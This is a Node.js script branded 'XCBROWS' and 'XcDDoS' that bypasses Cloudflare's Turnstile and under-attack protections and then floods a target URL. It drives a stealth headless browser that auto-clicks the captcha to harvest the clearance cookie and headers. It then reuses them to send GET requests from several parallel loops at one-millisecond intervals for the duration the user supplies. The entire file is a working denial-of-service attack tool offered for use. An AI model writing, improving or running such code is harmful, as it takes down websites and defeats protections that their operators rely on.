const puppeteer = require('puppeteer-extra');
const StealthPlugin = require('puppeteer-extra-plugin-stealth');
puppeteer.use(StealthPlugin());
var Xvfb = require('xvfb');
const os = require("os");
const { request } = require('undici'); // Moved up
const HttpsProxyAgent = require('http-proxy-agent').HttpsProxyAgent; // Corrected import for HttpsProxyAgent

const global = {
  browserLength: 0,
  timeOut: 30000
};

function checkTimeOut(startTime, endTime = new Date().getTime()) {
  return (endTime - startTime) > global.timeOut;
}

function formatLanguage(languages) {
  let str = '';
  if (languages[0]) str += `${languages[0]},${languages[1]};q=0.9`;
  if (languages[2]) str += `,${languages[2]};q=0.8`;
  if (languages[3]) str += `,${languages[3]};q=0.7`;
  return str;
}

async function browserCreator({ agent = null }) {
  try {
    var solve_status = true;

    const setSolveStatus = ({ status }) => {
      solve_status = status;
    };

    const autoSolve = ({ page }) => {
      return new Promise(async (resolve, reject) => {
        while (solve_status) {
          try {
            await sleep(1500);
            await checkStat({ page: page }).catch(err => { });
          } catch (err) { }
        }
        resolve();
      });
    };

    setSolveStatus({ status: true });

    try {
      var xvfbsession = new Xvfb({
        silent: true,
        xvfb_args: ['-screen', '0', '1920x1080x24', '-ac']
      });
      xvfbsession.startSync();
    } catch (err) { }

    const browser = await puppeteer.launch({
      headless: false,
      args: [
        '--no-sandbox',
        '--disable-setuid-sandbox',
        "--window-size=1920,1080"
      ],
      defaultViewport: {
        width: 1920,
        height: 1080
      },
      ignoreHTTPSErrors: true,
      targetFilter: target => !!target.url(),
    });

    var page = await browser.pages();
    page = page[0];

    if (agent) await page.setUserAgent(agent);

    browser.on('disconnected', async () => {
      try { xvfbsession.stopSync(); } catch (err) { }
      try { setSolveStatus({ status: false }) } catch (err) { }
    });

    autoSolve({ page: page, browser: browser });
    return { page, browser };
  } catch (err) {
    console.log(err.message);
    return false;
  }
}

const sleep = (ms) => {
  return new Promise(resolve => setTimeout(resolve, ms));
};

const checkStat = ({ page }) => {
  return new Promise(async (resolve, reject) => {
    var st = setTimeout(() => {
      clearInterval(st)
      resolve(false)
    }, 4000);
    try {
      const elements = await page.$$('[name="cf-turnstile-response"]');

      if (elements.length <= 0) return resolve(false);

      for (const element of elements) {
        try {
          const parentElement = await element.evaluateHandle(el => el.parentElement);

          const box = await parentElement.boundingBox();

          let x = box.x + 30;
          let y = box.y + box.height / 2;

          await page.mouse.click(x, y);
          try {
            x += 30
            await page.mouse.click(x, y);
          } catch (err) { }
          try {
            x += 30
            await page.mouse.click(x, y);
          } catch (err) { }
        } catch (err) { }
      }
      clearInterval(st)
      resolve(true)
    } catch (err) {
      clearInterval(st)
      resolve(false)
    }
  })
}

async function scrape(options) {
  global.browserLength++;
  const startTime = new Date().getTime();
  let brw = null;
  let headers = {};

  try {
    const { page, browser } = await browserCreator({ agent: options.agent });
    brw = browser;

    if (options.defaultCookies) await page.setCookie(...options.defaultCookies);

    const browserLanguages = await page.evaluate(() => navigator.languages);
    headers['accept-language'] = formatLanguage(browserLanguages);

    await page.setExtraHTTPHeaders({
      'accept-language': headers['accept-language']
    });

    if (!options.agent) options.agent = await page.evaluate(() => navigator.userAgent);

    await page.setRequestInterception(true);

    page.on('request', (request) => {
      if (['stylesheet', 'font', 'image', 'media'].includes(request.resourceType())) {
        request.abort();
      } else {
        request.continue();
        if (request.url() === options.url) {
          const reqHeaders = request.headers();
          delete reqHeaders['cookie'];
          headers = { ...headers, ...reqHeaders, host: new URL(options.url).hostname };
        }
      }
    });

    page.on('response', async (response) => {
      if (response.url().includes('/verify/turnstile') && options.mode === 'captcha') {
        try {
          const responseBody = await response.json();
          if (responseBody && responseBody.token) {
            const cookies = await page.cookies();
            global.browserLength--;
            await browser.close();
            return { code: 200, cookies, agent: options.agent, url: options.url, headers, turnstile: responseBody };
          }
        } catch (err) { }
      } else if (options.mode === 'captcha') {
        const checkToken = await page.evaluate(() => {
          const cfItem = document.querySelector('[name="cf-turnstile-response"]');
          return cfItem && cfItem.value && cfItem.value.length > 0 ? cfItem.value : false;
        }).catch(err => false);
        if (checkToken) {
          const cookies = await page.cookies();
          global.browserLength--;
          await browser.close();
          return { code: 200, cookies, agent: options.agent, url: options.url, headers, turnstile: { token: checkToken } };
        }
      }
    });

    await page.goto(options.url, {
      waitUntil: ['load', 'networkidle0']
    });

    const blocked = await page.evaluate(() => {
      const bodyText = document.body.innerText || "";
      return document.title.includes("Sorry, you have been blocked") || bodyText.includes("Sorry, you have been blocked");
    });

    if (blocked) {
      await browser.close();
      global.browserLength--;
      return { code: 403, message: "Blocked" };
    }

    if (options.mode === 'captcha') return;

    let cookies = false;

    while (!cookies) {
      try {
        cookies = await page.cookies();
        if (!cookies.find(cookie => cookie.name === 'cf_clearance')) cookies = false;
      } catch (err) {
        cookies = false;
      }
      await new Promise(resolve => setTimeout(resolve, 50));
      if (checkTimeOut(startTime)) {
        await browser.close();
        global.browserLength--;
        return { code: 500, message: 'Request Timeout' };
      }
    }

    headers['cookie'] = cookies.map(cookie => `${cookie.name}=${cookie.value}`).join('; ');

    await browser.close();
    global.browserLength--;

    return { code: 200, cookies, agent: options.agent, url: options.url, headers };
  } catch (err) {
    global.browserLength--;
    try { brw.close(); } catch (err) { }
    return { code: 500, message: err.message };
  }
}

// =====================================================================
// Flooding Function (Moved and Corrected)
// =====================================================================

async function flood(host, duration, rates, userAgent, cookies, headersbro, proxy = null) {
  const headersall = headersbro;
  const endTime = Date.now() + duration * 1000;
  console.log(headersall)
  // Use HttpsProxyAgent as imported at the top
  const agent = proxy ? new HttpsProxyAgent(proxy) : undefined; 

  async function sendRequest() {
    try {
      const response = await request(host, {
        method: 'GET',
        headers: {
          'User-Agent': userAgent,
          'accept': headersall['accept'],
          'accept-language': headersall['accept-language'],
          'accept-encoding': headersall['accept-encoding'],
          'cache-control': 'no-cache, no-store,private, max-age=0, must-revalidate',
          'upgrade-insecure-requests': '1',
          'sec-fetch-dest': headersall['sec-fetch-dest'],
          'sec-fetch-mode': headersall['sec-fetch-mode'],
          'sec-fetch-site': headersall['sec-fetch-site'],
          // 'TE' is often blocked by Cloudflare/proxies, consider removing/testing
          'TE': headersall['trailers'], 
          'x-requested-with': 'XMLHttpRequest',
          'pragma': 'no-cache',
          'cache-control': 'no-cache',
          'Cookie': cookies, // Use 'Cookie' with capital 'C'
        },
        dispatcher: agent,
      });
      if (response.statusCode === 429) {
        console.log(`[XcDDoS INFO] Rate Limited Trigered: 429 Too many requests.`);
      }
    } catch (error) {
     console.log(error);
    }
  }

  // Create a flood process for each CPU core (using rates as number of concurrent processes)
  const floodingPromises = [];
  for (let i = 0; i < rates; i++) {
    floodingPromises.push(new Promise((resolve) => {
      const intervalId = setInterval(() => {
        if (Date.now() >= endTime) {
          clearInterval(intervalId);
          resolve(); 
        } else {
          sendRequest();
        }
      }, 1); // 1ms interval for aggressive flooding
    }));
  }

  console.log(`[XcDDoS INFO] Rate : ${rates}\nAttack Duration : ${duration}s`);
  await Promise.all(floodingPromises);
  console.log("[+] Attack finished. Terminating script.");
  process.exit(0);
}

// =====================================================================
// Main Execution Block (Corrected to use the proper flood function)
// =====================================================================

const url = process.argv[2];
const time = parseInt(process.argv[3], 10);
// Use the number of CPU cores as the default flood rate
const rates = 5; //os.cpus().length; 

if (!url || !time) {
  console.log(`
XCBROWS V4.7.4.5 (Bypass Cloudflare Captcha / UAM)
  
Usage: node XCBROWS4745 <url> <time>`);
  process.exit();
}

(async () => {
  console.log(`Setting Up the Browser\n`);
  const response = await scrape({
    url: url,
  });
  if (response.code === 200) {
    // Call the correct flood function with collected data
    console.log(`Cloudflare Solved By XCDDOS\n\nTarget: ${url}\nCookie: ${response.headers.cookie}\nUser Agent: ${response.agent}`);
    await flood(url, time, rates, response.agent, response.headers.cookie, response.headers);

  } else {
    console.log(`[LOG] Request failed with message: ${response.message}`);
    process.exit(1);
  }
})();
